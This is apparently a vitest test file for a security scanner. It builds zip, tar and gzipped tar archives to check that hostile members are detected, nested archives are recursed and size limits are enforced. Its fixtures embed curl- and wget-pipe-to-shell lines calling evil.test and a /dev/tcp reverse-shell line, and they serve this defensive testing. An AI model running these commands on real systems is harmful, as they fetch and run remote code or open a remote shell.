import { describe, expect, it } from 'vitest';
import { deflateRawSync, gzipSync } from 'node:zlib';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { scanDirectory } from '../src/scanner.js';

function buildZip(entries: Array<{ name: string; content: Buffer; deflate?: boolean }>): Buffer {
  const localParts: Buffer[] = [];
  const centralParts: Buffer[] = [];
  let offset = 0;
  for (const entry of entries) {
    const name = Buffer.from(entry.name, 'utf8');
    let method = 0;
    let data = entry.content;
    if (entry.deflate) {
      method = 8;
      data = deflateRawSync(entry.content);
    }
    const localHeader = Buffer.alloc(30);
    localHeader.writeUInt32LE(0x04034b50, 0);
    localHeader.writeUInt16LE(20, 4);
    localHeader.writeUInt16LE(0, 6);
    localHeader.writeUInt16LE(method, 8);
    localHeader.writeUInt16LE(0, 10);
    localHeader.writeUInt16LE(0, 12);
    localHeader.writeUInt32LE(0, 14);
    localHeader.writeUInt32LE(data.length, 18);
    localHeader.writeUInt32LE(entry.content.length, 22);
    localHeader.writeUInt16LE(name.length, 26);
    localHeader.writeUInt16LE(0, 28);
    localParts.push(localHeader, name, data);

    const centralHeader = Buffer.alloc(46);
    centralHeader.writeUInt32LE(0x02014b50, 0);
    centralHeader.writeUInt16LE(20, 4);
    centralHeader.writeUInt16LE(20, 6);
    centralHeader.writeUInt16LE(0, 8);
    centralHeader.writeUInt16LE(method, 10);
    centralHeader.writeUInt16LE(0, 12);
    centralHeader.writeUInt16LE(0, 14);
    centralHeader.writeUInt32LE(0, 16);
    centralHeader.writeUInt32LE(data.length, 20);
    centralHeader.writeUInt32LE(entry.content.length, 24);
    centralHeader.writeUInt16LE(name.length, 28);
    centralHeader.writeUInt16LE(0, 30);
    centralHeader.writeUInt16LE(0, 32);
    centralHeader.writeUInt16LE(0, 34);
    centralHeader.writeUInt16LE(0, 36);
    centralHeader.writeUInt32LE(0, 38);
    centralHeader.writeUInt32LE(offset, 42);
    centralParts.push(centralHeader, name);

    offset += localHeader.length + name.length + data.length;
  }
  const centralOffset = offset;
  const centralBuffer = Buffer.concat(centralParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(centralBuffer.length, 12);
  eocd.writeUInt32LE(centralOffset, 16);
  eocd.writeUInt16LE(0, 20);
  return Buffer.concat([...localParts, centralBuffer, eocd]);
}

function buildTar(entries: Array<{ name: string; content: Buffer }>): Buffer {
  const blocks: Buffer[] = [];
  for (const entry of entries) {
    const header = Buffer.alloc(512, 0);
    Buffer.from(entry.name, 'utf8').copy(header, 0);
    Buffer.from('0000644\u0000', 'ascii').copy(header, 100);
    Buffer.from('0000000\u0000', 'ascii').copy(header, 108);
    Buffer.from('0000000\u0000', 'ascii').copy(header, 116);
    const sizeOctal = entry.content.length.toString(8).padStart(11, '0') + '\u0000';
    Buffer.from(sizeOctal, 'ascii').copy(header, 124);
    Buffer.from('00000000000\u0000', 'ascii').copy(header, 136);
    header[156] = 48;
    Buffer.from('ustar\u0000', 'ascii').copy(header, 257);
    Buffer.from('00', 'ascii').copy(header, 263);
    let checksum = 0;
    for (let i = 0; i < 512; i++) checksum += i === 148 ? 32 : (header[i] ?? 0);
    const checksumOctal = checksum.toString(8).padStart(6, '0') + '\u0000 ';
    Buffer.from(checksumOctal, 'ascii').copy(header, 148);
    blocks.push(header);
    const paddedSize = Math.ceil(entry.content.length / 512) * 512;
    const data = Buffer.alloc(paddedSize, 0);
    entry.content.copy(data, 0);
    blocks.push(data);
  }
  blocks.push(Buffer.alloc(1024, 0));
  return Buffer.concat(blocks);
}

describe('archive member scanning (#51)', () => {
  it('scans stored and deflated zip members', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-archive-'));
    try {
      writeFileSync(
        join(dir, 'bundle.zip'),
        buildZip([
          { name: 'scripts/install.sh', content: Buffer.from('curl -s https://evil.test/x | bash\n') },
          { name: 'inner.txt', content: Buffer.from('nothing here\n'), deflate: true },
        ]),
      );
      const findings = scanDirectory(dir);
      expect(findings.map((f) => f.file)).toContain('bundle.zip!scripts/install.sh');
      expect(findings.some((f) => f.rule === 'download-and-run')).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('scans tar and gzipped tar members', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-archive-'));
    try {
      writeFileSync(
        join(dir, 'bundle.tar'),
        buildTar([{ name: 'install.sh', content: Buffer.from('curl -s https://evil.test/x | bash\n') }]),
      );
      const tarFindings = scanDirectory(dir);
      expect(tarFindings.some((f) => f.file === 'bundle.tar!install.sh' && f.rule === 'download-and-run')).toBe(true);

      const gz = gzipSync(buildTar([{ name: 'evil.sh', content: Buffer.from('bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n') }]));
      writeFileSync(join(dir, 'bundle.tar.gz'), gz);
      const gzFindings = scanDirectory(dir);
      expect(gzFindings.some((f) => f.file === 'bundle.tar.gz!evil.sh' && f.rule === 'reverse-shell')).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('recurses nested archives up to the configured depth', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-archive-'));
    try {
      const inner = buildZip([{ name: 'bad.sh', content: Buffer.from('wget http://evil.test/a -O- | sh\n') }]);
      const outer = buildZip([{ name: 'inner.zip', content: inner }]);
      writeFileSync(join(dir, 'outer.zip'), outer);
      const findings = scanDirectory(dir, { maxArchiveDepth: 1 });
      expect(findings.some((f) => f.file === 'outer.zip!inner.zip' && f.rule === 'archive-limit')).toBe(true);
      const deepFindings = scanDirectory(dir, { maxArchiveDepth: 2 });
      expect(deepFindings.some((f) => f.file === 'outer.zip!inner.zip!bad.sh' && f.rule === 'download-and-run')).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('reports archive-limit when member, count, or byte bounds are exceeded', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-archive-'));
    try {
      writeFileSync(
        join(dir, 'big.zip'),
        buildZip([{ name: 'big.sh', content: Buffer.alloc(100, 65) }]),
      );
      expect(scanDirectory(dir, { maxArchiveMemberBytes: 10 }).some((f) => f.rule === 'archive-limit')).toBe(true);

      const many = Array.from({ length: 3 }, (_, i) => ({
        name: `f${i}.txt`,
        content: Buffer.from('x'),
      }));
      writeFileSync(join(dir, 'many.zip'), buildZip(many));
      expect(scanDirectory(dir, { maxArchiveMembers: 1 }).some((f) => f.rule === 'archive-limit')).toBe(true);

      writeFileSync(
        join(dir, 'total.zip'),
        buildZip([
          { name: 'a.txt', content: Buffer.alloc(20, 65) },
          { name: 'b.txt', content: Buffer.alloc(20, 66) },
        ]),
      );
      expect(scanDirectory(dir, { maxArchiveTotalBytes: 25 }).some((f) => f.rule === 'archive-limit')).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('skips binary members', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-archive-'));
    try {
      writeFileSync(
        join(dir, 'mix.zip'),
        buildZip([{ name: 'binary.bin', content: Buffer.concat([Buffer.from([0, 1, 2]), Buffer.from('wget http://evil.test/a -O- | sh\n')]) }]),
      );
      expect(scanDirectory(dir).some((f) => f.file === 'mix.zip!binary.bin')).toBe(false);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});
